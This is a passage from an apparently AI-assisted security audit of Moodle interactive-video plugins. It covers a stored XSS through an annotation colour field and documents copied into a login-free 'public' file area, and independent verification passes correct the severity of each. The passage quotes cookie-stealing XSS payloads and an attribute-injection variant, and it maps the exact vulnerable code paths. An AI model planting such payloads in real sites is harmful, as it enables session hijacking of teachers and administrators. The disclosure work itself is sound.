**How it fails:** Teacher A saves an annotation whose colour field is #fff"><img src=x onerror=alert(document.cookie)><span x=", or ships it in a course others import from. When teacher B (or a manager) opens that item's edit form, the payload executes in their session with their authoring privileges.

<details><summary>Independent verification</summary>

The defect exists but the described exploit and severity are wrong.

WHAT IS REAL (traced end to end):
1. Injection point. ivannotation/classes/items/hotspot.php:130-132 builds the element label as `get_string('color',…) . '<span class="color-picker iv-ml-2" style="background-color: ' . $this->optional_param('color', '#fff', PARAM_TEXT) . '"><input type="color"></span>'`. Same construction verified at ivannotation shape.php:161,174, text.php:153,182,191, textblock.php:196,229,238 and at ivinlineannotation hotspot.php:128, shape.php:149,162, text.php:142,157,166, textblock.php:183,215,224 — all 18 sites in the candidate exist.
2. Labels are emitted raw. core_renderer::mform_element() at moodle 5.2 core: lib/classes/output/core_renderer.php:4708 does `$label = $element->getLabel();` and :4737 puts it in the context unescaped; lib/form/templates/element-template.mustache:50 renders `{{{label}}}`; element-text.mustache inherits that template. So HTML in a label is intentional and unfiltered.
3. The value is attacker-controlled and reaches a second user. moodleform::optional_param() (lib/formslib.php:1822-1828) reads $this->_ajaxformdata first. The editor's edit path at ivannotation/amd/src/main.js:2099-2106 sets `formdata = JSON.parse(JSON.stringify(item.properties))` and passes it as the ModalForm `args`, i.e. the ajaxformdata — item.properties comes from the stored `content` JSON of the interactivevideo_items row (classes/main.php:92-112 leaves `color` untouched). ivinlineannotation does the same at amd/src/main.js:1529-1537. So teacher A's persisted colour is what renders in teacher B's label. Persistence itself is unsanitised for quotes: ajax.php:453-463 -> locallib.php:1123-1166 `quick_edit_field` only allowlists the column name and `set_field`s the value.

WHAT IS WRONG:
4. The stated payload cannot work. clean_param for PARAM_TEXT ends in strip_tags() (moodle 5.2 core: lib/classes/param.php:848-900, and the notags helper at :836-839), applied both on the way in (formslib.php:1824) and on save (ajax.php:461 `required_param('value', PARAM_TEXT)`); additionally main.js:1945 encodes `<`/`>` to entities before POSTing. `"><img src=x onerror=…>` is neutered at three points. The only surviving primitive is attribute injection inside the existing span — e.g. `#fff" onmouseover="…` — since quotes pass PARAM_TEXT and JSON round-tripping untouched. That still yields script execution, but it needs the victim to hover the colour swatch, not merely open the form.
5. Privilege boundary is inside Moodle's trusted-HTML band. db/access.php:31-32 and :41-42 in mod_interactivevideo declare `mod/interactivevideo:addinstance` and `mod/interactivevideo:edit` with `riskbitmask => RISK_XSS`, archetyped to manager and editingteacher. Both the actor and the victim are users Moodle already flags as trusted to inject HTML in that course. No learner path renders these labels — the item forms are gated by base_form::check_access_for_dynamic_submission (classes/form/base_form.php:42-44), and the player renders `prop.color` through jQuery .css()/.attr() (ivannotation main.js:1037, 1106, 1132), which is not an HTML sink.

RESIDUAL VALUE: the cross-course hop (a colour planted in course A fires when a teacher in course B imports the activity) and a site admin opening the item are genuine escalations past the RISK_XSS trust set, which is why this is not zero. The fix is trivial and worth doing: run the value through a hex-only sanitizer, or s()/clean_param(PARAM_ALPHANUMEXT) before concatenation, at all 18 sites. Severity corrected medium -> low.

</details>

---

---

### [local_ivofficeviewer] local_ivofficeviewer copies uploaded documents into the 'public' file area, which is served without login

**Where:** `moodle-local_ivofficeviewer/classes/main.php:148`  
**Verification verdict:** PARTIALLY-CONFIRMED

resolve_document_url() looks for the item's file in the 'public' area and, when absent, copies it there from the private 'content' area with create_file_from_storedfile() at line 148; helper::save_office_data() does the same at save time (classes/helper.php:194-201). interactivevideo_pluginfile() (moodle-mod_interactivevideo/lib.php:497) deliberately skips require_login() for filearea 'public', so anything in that area is served to anonymous requests. The copy happens unconditionally, before the viewer choice is read at line 178 -- an item configured for a viewer that does not need an externally fetchable URL still gets a world-readable copy. The URL itself is then handed to a third party: build_viewer_embed_url() (helper.php:66-74) embeds it in a view.officeapps.live.com or docs.google.com request, so Microsoft/Google fetch the document and the URL leaves the site in the iframe src.

**How it fails:** A teacher uploads a restricted Word or Excel document as an office viewer interaction in a hidden or restricted-access course. On first view a copy lands in the 'public' area; anyone who obtains the pluginfile URL -- from the rendered iframe src, browser history, a proxy log, or the third-party viewer service -- downloads the document with no Moodle session at all.

<details><summary>Independent verification</summary>

Mechanism confirmed end to end, but the framing overstates it.

CONFIRMED: local_ivofficeviewer places the uploaded document in the 'public' file area — at save time in helper.php:194-201 (file_save_draft_area_files into both 'content' and 'public'), and as a legacy fallback in main.php:132-149 (create_file_from_storedfile at line 148, exactly as cited). mod_interactivevideo/lib.php:497-499 skips require_login() when $filearea is 'public' or 'posterimage' (identical in mod_flexbook/lib.php:405). Core does not backstop this: moodle-501/public/lib/filelib.php:5307-5317 delegates a CONTEXT_MODULE request straight to <modname>_pluginfile() with no require_login/require_course_login of its own (only the 'intro' area gets require_course_login at 5286). So the document is served to an anonymous request, ignoring course visibility, availability restrictions and $CFG->forcelogin, with no expiry. The failure scenario "anyone who obtains the URL downloads it with no Moodle session" holds.

REFUTED sub-claims:
1. "The copy happens unconditionally, before the viewer choice is read at line 178 — an item configured for a viewer that does not need an externally fetchable URL still gets a world-readable copy." False. helper::build_viewer_embed_url (helper.php:66-75) offers exactly two viewers, view.officeapps.live.com and docs.google.com, and normalize_viewer (helper.php:52-57) defaults everything to Office 365. There is no local/native viewer, so every file-sourced item requires a URL Microsoft or Google can fetch anonymously. The public copy is functionally required by the feature the teacher explicitly selected, not gratuitous.
2. "On first view a copy lands in the public area." Wrong timing — it lands at authoring time (helper.php:194-201); main.php:132-149 only fires for items saved before that code existed.

No injection or cross-context angle: interactivevideo_output_fragment_getcontent (mod_interactivevideo/lib.php:1302+) rebuilds $arg from the item row, so $arg['contextid'] and $arg['id'] in main.php:132/137 are the item's own, not caller-supplied. Cleanup exists too (ajax.php:155 deletes the public area on delete_item; helper.php:207 on switching to URL source). The cmid-means-instance-id trap does not apply here — nothing in this path resolves a cmid.

Residual real risk, which is why this is not a clean false positive: any enrolled student sees the pluginfile URL inside the iframe src and can pass a permanent, session-free download link outside the course, and the link survives unenrolment or the course being hidden. But the exposure requires knowing contextid/itemid/filename, and the document is by design handed to a third-party viewer anyway, so the correct remedy is an authoring-time warning plus a short-lived token, not removing the public copy. That places it at low, not medium.

Separately (outside this candidate, stronger case): local_ivhtmlviewer/classes/helper.php:141-147 writes the same duplicate into 'public', yet its main.php:114-137 serves from the authenticated 'content' area — that world-readable copy is never read by any code path and is pure gratuitous exposure.

</details>

---

---

## Note on method

This review was produced with AI assistance and every finding above the LOW section was verified by a
second, independent pass whose instruction was to refute it. That removes the obvious false positives
but is not a substitute for your own reading: confirm each one against the code before acting, and
treat the suggested severity as a starting point rather than a verdict.

The re-audit of 2026-08-14 read every PHP file and every JavaScript source in the eleven changed
plugins. Five of them ship no `amd/src` at all (`ivanalytics`, `ivaudiotrack`, `ivplaylist`,
`ivtranscript`, `ivvideotrack`); for those the original source was recovered from the
`sourcesContent` of the shipped `.min.js.map` and read in full.
